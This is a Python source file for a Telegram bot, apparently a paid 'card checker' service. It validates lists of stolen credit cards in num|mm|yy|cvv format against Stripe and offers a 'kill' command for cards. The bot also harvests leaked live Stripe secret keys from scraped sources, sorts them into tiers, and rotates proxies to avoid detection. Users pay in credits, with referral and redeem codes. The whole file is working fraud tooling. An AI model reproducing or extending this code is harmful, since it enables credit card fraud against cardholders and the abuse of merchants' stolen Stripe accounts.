import asyncio
import time

from aiogram import F, Router
from aiogram.filters import BaseFilter, Command, StateFilter
from aiogram.fsm.context import FSMContext
from aiogram.types import Message

import config
import cards
import harvest
import keys
import proxy
import report
import storage
import stripe_api

router = Router(name="main")

ASK_CHK = "ask_chk"
ASK_FUK = "ask_fuk"
MIDF = "┠───────────────────"

KNOWN = {
    "start", "help", "cmds", "chk", "chl", "fuk", "kill", "pool", "me", "stats",
    "keys", "ping", "id", "whoami", "claim", "daily", "ref", "refer", "redeem",
    "build", "seed", "fill", "harvest", "diag", "testkey", "reval", "revoke",
    "code", "codes", "addkey", "block", "health", "top",
}


def _cmd(t: str) -> str:
    return (t or "").split(maxsplit=1)[0].lstrip("/").split("@")[0].lower()


def _rest(m: Message) -> str:
    return (m.text or "").partition(" ")[2].strip()


def _fmt(n: float) -> str:
    return str(int(n)) if float(n).is_integer() else f"{n:g}"


class IsAdmin(BaseFilter):
    async def __call__(self, m: Message) -> bool:
        return storage.is_admin(m.from_user.id)


class NotKnown(BaseFilter):
    async def __call__(self, m: Message) -> bool:
        return _cmd(m.text or "") not in KNOWN


async def _daily(m: Message) -> str:
    if await storage.daily(m.from_user.id):
        return f"\n🎁 Daily +{_fmt(config.DAILY_CREDITS)} credits!"
    return ""


async def _need(m: Message, cost: float) -> bool:
    uid = m.from_user.id
    if storage.is_admin(uid):
        return True
    bal = storage.balance(uid)
    if bal >= cost:
        return True
    await m.answer(
        f"🪙 <b>Credits kam hain</b>\n{MIDF}\n"
        f"┠ balance: {_fmt(bal)}\n┠ chahiye: {_fmt(cost)}\n"
        f"┖ 🎁 /daily ya /redeem CODE"
    )
    return False


async def _key() -> str:
    return keys.pick(2) or keys.pick(1)


# ── admin ───────────────────────────────────────────────────────

@router.message(Command("seed"), IsAdmin())
async def a_seed(m: Message):
    harvest.start()
    await m.answer("🌱 Harvest <b>ON</b>\n🛰 /harvest se status dekho")


@router.message(Command("fill"), IsAdmin())
async def a_fill(m: Message):
    harvest.start()
    w = await m.answer("🧹 <b>Harvest running…</b>")
    f = await harvest.light()
    p = await harvest.deep(15)
    await w.edit_text(
        f"{report.TOP}\n📦 <b>FILL</b>\n{MIDF}\n"
        f"🔎 found: {f}\n✅ promoted: {p}\n"
        f"📊 tier1: {keys.count(1)} | tier2: {keys.count(2)}\n"
        f"🕒 {report.ts()}\n{report.END}"
    )


@router.message(Command("harvest"), IsAdmin())
async def a_harvest(m: Message):
    st = "🟢 ON" if harvest.RUN else "🔴 OFF"
    src = "\n".join(f"┠ {u} → {s}" for u, s in list(harvest.LAST["src"].items())[-9:]) or "┠ -"
    await m.answer(
        f"{report.TOP}\n🛰 <b>HARVEST</b>\n{MIDF}\n"
        f"state: {st}\nround: {harvest.ROUND}\n"
        f"last found: {harvest.LAST['found']}\n"
        f"last promoted: {harvest.LAST['promoted']}\n"
        f"seen: {len(harvest.SEEN)}\n{MIDF}\nsources:\n{src}\n"
        f"🕒 {report.ts()}\n{report.END}"
    )


@router.message(Command("diag"), IsAdmin())
async def a_diag(m: Message):
    w = await m.answer("🩺 <b>Testing sources…</b>")
    out = []
    for u in harvest.SRC:
        url, st, n = await harvest._hit(u)
        out.append(f"{'✅' if st == 200 else '❌'} {st} · +{n} · {url[:40]}")
    await w.edit_text("🩺 <b>DIAG</b>\n" + "\n".join(out))


@router.message(Command("testkey"), IsAdmin())
async def a_testkey(m: Message):
    k = _rest(m)
    if not k.startswith("sk_live_"):
        await m.answer("🔑 Format: <code>/testkey sk_live_...</code>")
        return
    px = await proxy.pick()
    r = await stripe_api.auth(k, px or None)
    if r.get("status") == 200:
        await keys.add(k, 2)
        await m.answer(f"✅ <b>VALID</b> → tier2\n🔑 <code>{k[:20]}…</code>\n📊 keys: {keys.count()}")
    else:
        await m.answer(f"❌ <b>INVALID</b> ({r.get('status')})\n📟 {r.get('code')}")


@router.message(Command("reval"), IsAdmin())
async def a_reval(m: Message):
    k = _rest(m)
    if not k:
        await m.answer("♻️ Format: <code>/reval sk_live_...</code>")
        return
    px = await proxy.pick()
    r = await stripe_api.auth(k, px or None)
    if r.get("status") == 200:
        await keys.promote(k)
        await m.answer("✅ valid → tier2")
    else:
        await keys.remove(k)
        await m.answer(f"❌ invalid ({r.get('status')}) → pool se hata diya")


@router.message(Command("revoke"), IsAdmin())
async def a_revoke(m: Message):
    k = _rest(m)
    ok = await keys.remove(k) if k else False
    await m.answer("🚫 hata diya" if ok else "👎 key pool me nahi")


@router.message(Command("addkey"), IsAdmin())
async def a_addkey(m: Message):
    k = _rest(m)
    if not k.startswith("sk_live_"):
        await m.answer("➕ Format: <code>/addkey sk_live_...</code>")
        return
    ok = await keys.add(k, 1)
    await m.answer(f"{'✅ added' if ok else '👎 already'}\n📊 keys: {keys.count()}")


@router.message(Command("code"), IsAdmin())
async def a_code(m: Message):
    parts = _rest(m).split()
    if len(parts) != 2:
        await m.answer("🎟 Format: <code>/code 35 5m</code>  (s/m/h/d)")
        return
    try:
        cred = float(parts[0])
        n = int(parts[1][:-1])
        secs = n * {"s": 1, "m": 60, "h": 3600, "d": 86400}[parts[1][-1].lower()]
    except Exception:
        await m.answer("❌ galat number ya unit (s/m/h/d)")
        return
    if cred <= 0 or secs <= 0:
        await m.answer("❌ values > 0 chahiye")
        return
    c = await storage.code_new(cred, secs, m.from_user.id)
    await m.answer(
        f"{report.TOP}\n🎟 <b>CODE BANAYA</b>\n{MIDF}\n"
        f"<code>{c}</code>\n🪙 {_fmt(cred)} credits\n"
        f"⏳ valid: {parts[1]}\n{MIDF}\n"
        f"👉 /redeem {c}\n🕒 {report.ts()}\n{report.END}"
    )


@router.message(Command("codes"), IsAdmin())
async def a_codes(m: Message):
    rows = storage.codes_active()
    if not rows:
        await m.answer("📜 koi active code nahi")
        return
    txt = "\n".join(
        f"┠ <code>{k}</code> · {_fmt(v['c'])} · {int(v['exp'] - time.time())}s"
        for k, v in rows[:25]
    )
    await m.answer(f"{report.TOP}\n📜 <b>ACTIVE CODES</b>\n{MIDF}\n{txt}\n{report.END}")


@router.message(Command("block"), IsAdmin())
async def a_block(m: Message):
    b = _rest(m)
    if not b.isdigit() or len(b) < 6:
        await m.answer("⛔ Format: <code>/block 414709</code>")
        return
    ok = await storage.bin_block(b)
    await m.answer("⛔ bin block" if ok else "👎 already")


@router.message(Command("health"), IsAdmin())
async def a_health(m: Message):
    await m.answer(
        f"{report.TOP}\n❤️ <b>HEALTH</b>\n{MIDF}\n"
        f"build: {config.BUILD}\nproxy: {len(proxy.POOL)} live\n"
        f"keys: t1 {keys.count(1)} / t2 {keys.count(2)}\n"
        f"harvest: {'ON' if harvest.RUN else 'OFF'} r{harvest.ROUND}\n"
        f"users: {len(storage.DB['users'])}\n🕒 {report.ts()}\n{report.END}"
    )


@router.message(Command("top"), IsAdmin())
async def a_top(m: Message):
    rows = storage.top(10)
    if not rows:
        await m.answer("📊 data nahi")
        return
    txt = "\n".join(f"┠ {i+1}. <code>{k}</code> · live {v['live']} · chk {v['chk']}"
                    for i, (k, v) in enumerate(rows))
    await m.answer(f"{report.TOP}\n🏆 <b>TOP</b>\n{MIDF}\n{txt}\n{report.END}")


# ── user ────────────────────────────────────────────────────────

@router.message(Command("start"))
async def h_start(m: Message):
    arg = _rest(m)
    if arg.startswith("ref_"):
        try:
            if await storage.ref(m.from_user.id, int(arg[4:])):
                await m.answer(f"🎁 Referral +{_fmt(config.REF_CREDITS)} referrer ko!")
        except Exception:
            pass
    await m.answer(
        f"👑 <b>{config.BOT_NAME}</b> {config.BUILD}\n{MIDF}\n"
        f"✅ /chk &lt;card&gt; — 1 credit\n"
        f"📦 /chk multi-line — 0.5/card\n"
        f"🔪 /fuk &lt;card&gt; — 3 credits\n"
        f"🎁 /daily — 50 free credits\n"
        f"👥 /ref — +10 per invite\n"
        f"🎯 /pool · 👤 /me · 🤖 /help"
    )


@router.message(Command("help", "cmds"))
async def h_help(m: Message):
    txt = (
        f"{report.TOP}\n👑 @{m.from_user.username or m.from_user.id}\n{MIDF}\n"
        "🤖 <b>Commands</b>\n\n"
        "✅ /chk &lt;card&gt; · 1 credit\n"
        "📦 /chk (multi-line) · 0.5/card\n"
        "🔪 /fuk &lt;card&gt; · 3 credits\n"
        "🎁 /daily · 50 credits / 24h\n"
        "👥 /ref · invite +10\n"
        "🎟 /redeem CODE\n"
        "🎯 /pool · 👤 /me · /stats · /keys · /ping · /id · /whoami · /claim\n"
        f"🛠 /build {config.BUILD}"
    )
    if storage.is_admin(m.from_user.id):
        txt += (
            f"\n{MIDF}\n⚙️ <b>Admin</b>\n"
            "🌱 /seed · 🧹 /fill · 🛰 /harvest · 🩺 /diag\n"
            "🔑 /testkey · ♻️ /reval · 🚫 /revoke · ➕ /addkey\n"
            "🎟 /code &lt;credits&gt; &lt;time&gt; · 📜 /codes\n"
            "⛔ /block &lt;bin&gt; · ❤️ /health · 🏆 /top"
        )
    await m.answer(txt)


@router.message(Command("build"))
async def h_build(m: Message):
    await m.answer(f"🛠 build <code>{config.BUILD}</code>\n📅 {config.BUILD_TS}\n🔑 keys: {keys.count()}")


async def _do_check(card: dict) -> dict:
    key = await _key()
    if not key:
        return {"status": "err", "code": "nokey", "msg": "pool khaali — /addkey karo", "ms": 0, "px": ""}
    px = await proxy.pick()
    r = await stripe_api.check(card, key, px or None)
    r["key"] = key
    r["px"] = px
    return r


async def _chk_run(m: Message, raw: str):
    cs = cards.parse_many(raw)
    if not cs:
        await m.answer("❌ koi valid card nahi\nFormat: <code>num|mm|yy|cvv</code>")
        return
    n = len(cs)
    cost = n * (config.COST_CHK_MASS if n > config.MASS_MIN else config.COST_CHK)
    day = await _daily(m)
    if not await _need(m, cost):
        return

    if n == 1:
        w = await m.answer("⏳ <b>Checking…</b>")
        r = await _do_check(cs[0])
        await storage.charge(m.from_user.id, config.COST_CHK)
        await storage.bump(m.from_user.id, "chk", r["status"])
        await w.edit_text(
            report.card_block("✅ <b>CHECK</b>", cs[0]["s"], m.from_user,
                              r.get("px", ""), r, r.get("key", ""), config.COST_CHK) + day
        )
        return

    w = await m.answer(report.mass_header(n, cost) + "⏳ shuru…")
    sem = asyncio.Semaphore(6)
    out: list[tuple[dict, dict]] = []
    done = 0

    async def one(c: dict):
        nonlocal done
        async with sem:
            r = await _do_check(c)
            await storage.bump(m.from_user.id, "chk", r["status"])
            out.append((c, r))
            done += 1
            if done % 5 == 0:
                try:
                    await w.edit_text(report.mass_header(n, cost) + f"⏳ {done}/{n}")
                except Exception:
                    pass

    await asyncio.gather(*(one(c) for c in cs))
    await storage.charge(m.from_user.id, cost)
    live = sum(1 for _, r in out if r["status"] == "live")
    body = "".join(report.mass_line(i, c["s"], r) for i, (c, r) in enumerate(out))
    await w.edit_text(
        report.mass_header(n, cost)
        + f"✅ live: {live}\n{MIDF}\n{body[:3500]}\n"
        f"🕒 {report.ts()}\n{report.END}{day}"
    )


@router.message(Command("chk", "chl"))
async def h_chk(m: Message, state: FSMContext):
    raw = _rest(m)
    if not raw:
        await state.set_state(ASK_CHK)
        await m.answer("✅ <b>Card bhejo</b>\n<code>num|mm|yy|cvv</code>\n(multi-line bhi chalega)")
        return
    await state.clear()
    await _chk_run(m, raw)


async def _fuk_run(m: Message, raw: str):
    c = cards.parse(raw.strip().splitlines()[0])
    if not c:
        await m.answer("❌ galat format\n<code>num|mm|yy|cvv</code>")
        return
    day = await _daily(m)
    if not await _need(m, config.COST_KILL):
        return
    key = await _key()
    if not key:
        await m.answer("🔑 pool khaali — /addkey karo")
        return
    w = await m.answer("🔪 <b>Killing…</b>")
    px = await proxy.pick()
    r = await stripe_api.kill(c, key, px or None)
    await storage.charge(m.from_user.id, config.COST_KILL)
    await storage.bump(m.from_user.id, "kill", r["status"])
    await w.edit_text(
        report.card_block("🔪 <b>KILL</b>", c["s"], m.from_user, px, r, key, config.COST_KILL) + day
    )


@router.message(Command("fuk", "kill"))
async def h_fuk(m: Message, state: FSMContext):
    raw = _rest(m)
    if not raw:
        await state.set_state(ASK_FUK)
        await m.answer(f"🔪 <b>Card bhejo</b>\n<code>num|mm|yy|cvv</code>\n🪙 {_fmt(config.COST_KILL)} credits")
        return
    await state.clear()
    await _fuk_run(m, raw)


# ── state pastes (StateFilter — commands ko chhoote hi nahi) ─────

@router.message(StateFilter(ASK_CHK), F.text)
async def p_chk(m: Message, state: FSMContext):
    await state.clear()
    await _chk_run(m, m.text)


@router.message(StateFilter(ASK_FUK), F.text)
async def p_fuk(m: Message, state: FSMContext):
    await state.clear()
    await _fuk_run(m, m.text)


# ── info ────────────────────────────────────────────────────────

@router.message(Command("pool"))
async def h_pool(m: Message):
    t1, t2 = keys.count(1), keys.count(2)
    await m.answer(
        f"{report.TOP}\n🎯 <b>POOL</b>\n{MIDF}\n"
        f"🟡 tier1: {t1}\n🟢 tier2: {t2}\n📦 total: {t1 + t2}\n"
        f"🌐 proxy: {len(proxy.POOL)}\n🕒 {report.ts()}\n{report.END}"
    )


@router.message(Command("me", "stats"))
async def h_me(m: Message):
    uid = m.from_user.id
    day = await _daily(m)
    p = storage.get(uid)
    t0 = time.monotonic()
    w = await m.answer("⏳")
    ms = int((time.monotonic() - t0) * 1000)
    await storage.set_ping(uid, ms)
    await w.edit_text(
        f"{report.TOP}\n👑 @{m.from_user.username or uid}\n{MIDF}\n"
        f"👤 <b>Your data</b>\n"
        f"🪙 {_fmt(storage.balance(uid))} (bonus {_fmt(p['bonus'])})\n"
        f"🧠 {p['total']} · 📊 {p['chk']}\n"
        f"✅ {p['live']} · ❌ {p['dead']} · ♻️ {p['blocked']} · 🔪 {p['kill']}\n"
        f"👥 refs {p['refs']}\n⚙️ admin: {'YES' if storage.is_admin(uid) else 'NO'}\n"
        f"🕒 {report.ts()}{day}"
    )


@router.message(Command("keys"))
async def h_keys(m: Message):
    await m.answer(f"🔑 t1 {keys.count(1)} · t2 {keys.count(2)} · total {keys.count()}")


@router.message(Command("ping"))
async def h_ping(m: Message):
    t0 = time.monotonic()
    w = await m.answer("🏓")
    ms = int((time.monotonic() - t0) * 1000)
    await storage.set_ping(m.from_user.id, ms)
    await w.edit_text(f"🏓 {ms} ms")


@router.message(Command("id"))
async def h_id(m: Message):
    await m.answer(f"🆔 <code>{m.from_user.id}</code>")


@router.message(Command("whoami"))
async def h_whoami(m: Message):
    u = m.from_user
    await m.answer(
        f"🆔 {u.id}\n👤 @{u.username or '-'}\n"
        f"⚙️ admin: {'YES' if storage.is_admin(u.id) else 'NO'}\n"
        f"👑 owner: {config.OWNER_NAME or '-'}\n"
        f"🛠 build: {config.BUILD}\n🔑 keys: {keys.count()}"
    )


@router.message(Command("claim"))
async def h_claim(m: Message):
    if storage.is_admin(m.from_user.id):
        await m.answer("⚙️ pehle se admin ho")
        return
    ok = await storage.claim(m.from_user.id)
    await m.answer("👑 <b>Admin ban gaya</b>" if ok else "👎 claim band — admin maujood hai")


@router.message(Command("daily"))
async def h_daily(m: Message):
    if await storage.daily(m.from_user.id):
        await m.answer(
            f"🎁 +{_fmt(config.DAILY_CREDITS)} credits\n"
            f"🪙 balance: {_fmt(storage.balance(m.from_user.id))}"
        )
    else:
        p = storage.get(m.from_user.id)
        left = int(86400 - (time.time() - p["daily"]))
        await m.answer(f"⏳ agla daily: {left // 3600}h {(left % 3600) // 60}m baad")


@router.message(Command("ref", "refer"))
async def h_ref(m: Message):
    me = m.from_user.id
    uname = config.BOT_USERNAME or (await m.bot.me()).username
    p = storage.get(me)
    await m.answer(
        f"{report.TOP}\n👥 <b>REFERRAL</b>\n{MIDF}\n"
        f"🔗 <code>https://t.me/{uname}?start=ref_{me}</code>\n"
        f"🎁 har naya user: +{_fmt(config.REF_CREDITS)} credits\n"
        f"📊 tumhare refs: {p['refs']}\n{report.END}"
    )


@router.message(Command("redeem"))
async def h_redeem(m: Message):
    c = _rest(m)
    if not c:
        await m.answer("🎟 Format: <code>/redeem CODE</code>")
        return
    ok, msg = await storage.redeem(m.from_user.id, c)
    await m.answer(("✅ " if ok else "❌ ") + msg
                   + (f"\n🪙 balance: {_fmt(storage.balance(m.from_user.id))}" if ok else ""))


@router.message(NotKnown())
async def h_bad(m: Message):
    await m.answer(f"👎 Invalid command /{_cmd(m.text or '')}\n🤖 /help se list dekho")